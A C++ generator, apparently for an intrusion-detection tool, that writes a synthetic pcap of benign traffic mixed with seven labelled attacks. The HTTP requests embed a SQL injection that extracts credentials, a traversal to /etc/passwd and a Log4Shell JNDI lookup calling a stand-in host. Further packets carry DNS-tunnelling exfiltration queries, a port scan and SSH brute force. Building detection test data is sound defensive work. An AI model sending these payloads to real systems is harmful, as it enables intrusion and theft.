// Generates demo.pcap: benign office traffic plus seven attack scenarios.
// Every address is from documentation ranges (RFC 5737) or private space.
#include <cstdio>
#include <random>
#include <string>

#include "netguard/pcap_writer.hpp"

using namespace netguard;
using namespace netguard::craft;

int main(int argc, char** argv) {
  if (argc > 1 && argv[1][0] == '-') {
    std::fprintf(stderr, "usage: %s [out.pcap] [benign_flows]\n"
                         "writes deterministic benign traffic plus 7 labelled attacks\n", argv[0]);
    return argv[1] == std::string("-h") || argv[1] == std::string("--help") ? 0 : 2;
  }
  std::string path = argc > 1 ? argv[1] : "demo.pcap";
  std::size_t benign_flows = argc > 2 ? std::stoul(argv[2]) : 300;
  PcapWriter w(path);
  if (!w.ok()) {
    std::fprintf(stderr, "cannot write %s\n", path.c_str());
    return 1;
  }
  std::mt19937 rng(7);
  double t = 1795683600.0;  // 2026-11-26 09:00:00 UTC
  auto tick = [&](double max = 0.05) { t += std::uniform_real_distribution<double>(0.0005, max)(rng); return t; };
  auto client = [&] { return "10.0.0." + std::to_string(std::uniform_int_distribution<int>(20, 120)(rng)); };

  // Benign: HTTP to the internal web server and an external site, DNS lookups, pings, one VLAN-tagged flow.
  const char* pages[] = {"/", "/products?id=42", "/about", "/static/app.js", "/api/orders?limit=20"};
  for (std::size_t i = 0; i < benign_flows; ++i) {
    std::string c = client();
    auto sport = static_cast<std::uint16_t>(40000 + i);
    Endpoint cl{c, sport}, srv{i % 3 ? "10.0.0.5" : "93.184.216.34", 80};
    w.add(tick(), ipv4_frame(Proto::Tcp, cl, srv, "", tcpflag::SYN));
    w.add(tick(0.01), ipv4_frame(Proto::Tcp, srv, cl, "", tcpflag::SYN | tcpflag::ACK));
    w.add(tick(0.01), ipv4_frame(Proto::Tcp, cl, srv, "", tcpflag::ACK));
    std::string req = std::string("GET ") + pages[i % 5] + " HTTP/1.1\r\nHost: shop.example\r\nUser-Agent: Mozilla/5.0\r\n\r\n";
    w.add(tick(0.01), ipv4_frame(Proto::Tcp, cl, srv, req));
    w.add(tick(0.02), ipv4_frame(Proto::Tcp, srv, cl, "HTTP/1.1 200 OK\r\nContent-Length: 12\r\n\r\nhello world!"));
    w.add(tick(0.01), ipv4_frame(Proto::Tcp, cl, srv, "", tcpflag::FIN | tcpflag::ACK));
    if (i % 4 == 0) {
      w.add(tick(), ipv4_frame(Proto::Udp, {c, static_cast<std::uint16_t>(53000 + i)}, {"10.0.0.2", 53},
                               std::string(reinterpret_cast<const char*>(dns_query("www.example.com").data()),
                                           dns_query("www.example.com").size())));
    }
    if (i % 50 == 0) w.add(tick(), ipv4_frame(Proto::Icmp, {c, 0}, {"10.0.0.1", 0}, "abcdefgh"));
  }
  w.add(tick(), ipv4_frame(Proto::Tcp, {"10.0.0.30", 51000}, {"10.0.0.5", 443}, "", tcpflag::SYN, 42));

  // 1. Port scan: 300 SYNs from one external host in ~3 s.
  for (std::uint16_t port = 1; port <= 300; ++port)
    w.add(tick(0.01), ipv4_frame(Proto::Tcp, {"203.0.113.50", 61000}, {"10.0.0.5", port}, "", tcpflag::SYN));

  // 2. SSH brute force: 40 connection attempts in ~40 s.
  for (int i = 0; i < 40; ++i)
    w.add(tick(1.0), ipv4_frame(Proto::Tcp, {"203.0.113.77", static_cast<std::uint16_t>(50000 + i)}, {"10.0.0.10", 22},
                                "", tcpflag::SYN));

  // 3. SQL injection, 4. path traversal, 5. Log4Shell probe (all from outside to the web server).
  w.add(tick(), ipv4_frame(Proto::Tcp, {"198.51.100.23", 45555}, {"10.0.0.5", 80},
                           "GET /products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1\r\n"
                           "Host: shop.example\r\n\r\n"));
  w.add(tick(), ipv4_frame(Proto::Tcp, {"198.51.100.23", 45556}, {"10.0.0.5", 80},
                           "GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: shop.example\r\n\r\n"));
  w.add(tick(), ipv4_frame(Proto::Tcp, {"198.51.100.99", 45557}, {"10.0.0.5", 80},
                           "GET / HTTP/1.1\r\nHost: shop.example\r\nUser-Agent: ${jndi:ldap://198.51.100.99/a}\r\n\r\n"));

  // 6. DNS tunnelling: base32-like chunks of "exfiltrated" data as subdomains.
  const char* alphabet = "abcdefghijklmnopqrstuvwxyz234567";
  for (int q = 0; q < 12; ++q) {
    std::string label;
    for (int k = 0; k < 52; ++k) label += alphabet[std::uniform_int_distribution<int>(0, 31)(rng)];
    auto query = dns_query(label + ".c" + std::to_string(q) + ".exfil.example.net", static_cast<std::uint16_t>(q));
    w.add(tick(0.5), ipv4_frame(Proto::Udp, {"10.0.0.42", static_cast<std::uint16_t>(52000 + q)}, {"10.0.0.2", 53},
                                std::string(query.begin(), query.end())));
  }

  // 7. EICAR test file downloaded by an internal client.
  w.add(tick(), ipv4_frame(Proto::Tcp, {"93.184.216.34", 80}, {"10.0.0.55", 41000},
                           "HTTP/1.1 200 OK\r\n\r\nX5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"));

  // Malformed frames: truncated IPv4 header and IHL < 5. The engine must count, not crash.
  auto bad = ipv4_frame(Proto::Tcp, {"10.0.0.66", 1}, {"10.0.0.5", 80}, "");
  w.add(tick(), Bytes(bad.begin(), bad.begin() + 20));
  bad[14] = 0x43;
  w.add(tick(), bad);

  std::fprintf(stderr, "wrote %zu packets to %s\n", w.count(), path.c_str());
  return 0;
}
